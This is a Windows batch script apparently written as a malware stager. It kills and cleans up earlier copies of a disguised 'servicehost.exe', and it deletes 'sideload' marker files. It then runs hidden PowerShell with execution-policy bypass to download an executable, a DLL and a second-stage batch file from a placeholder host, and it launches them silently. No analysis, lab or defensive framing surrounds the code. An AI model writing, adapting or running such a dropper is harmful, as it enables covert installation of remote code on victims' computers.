@echo off
setlocal
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$r=$env:PUBLIC+'\agent'; Get-CimInstance Win32_Process | Where-Object {($_.ExecutablePath -eq ($r+'\wf\servicehost.exe')) -or ($_.ExecutablePath -like ($r+'\run_*\servicehost.exe')) -or ($_.ExecutablePath -eq ($env:TEMP+'\adobe_wf\servicehost.exe')) -or ($_.ExecutablePath -like ($env:LOCALAPPDATA+'\Programs\Python3_test\python*.exe'))} | ForEach-Object {Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue}; Get-ChildItem $r -Recurse -Force -File -ErrorAction SilentlyContinue | Where-Object {($_.Extension -eq '.lck') -or ($_.Name -in 'sideload.once','bat.once','sideload.count')} | Remove-Item -Force -ErrorAction SilentlyContinue; Remove-Item ($r+'\old-stage') -Recurse -Force -ErrorAction SilentlyContinue"
for /f %%G in ('powershell -NoProfile -Command "New-Guid"') do set "D=%PUBLIC%\agent\run_%%G"
set "PT=%D%\pt"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul

powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$d='%D%'; try{Invoke-WebRequest -UseBasicParsing 'http://example.invalid/servicehost.exe' -OutFile ($d+'\servicehost.exe')}catch{}; try{Invoke-WebRequest -UseBasicParsing 'http://example.invalid/helper.dll' -OutFile ($d+'\helper.dll')}catch{}"
start "" /b "%D%\servicehost.exe"
start "" /b "%D%\servicehost.exe"

powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$d='%D%'; try{Invoke-WebRequest -UseBasicParsing 'http://example.invalid/stage.bat' -OutFile ($d+'\pure.bat')}catch{}"
start "" /b cmd.exe /c "set TEMP=%PT%&set TMP=%PT%&call %D%\pure.bat"
endlocal
exit /b
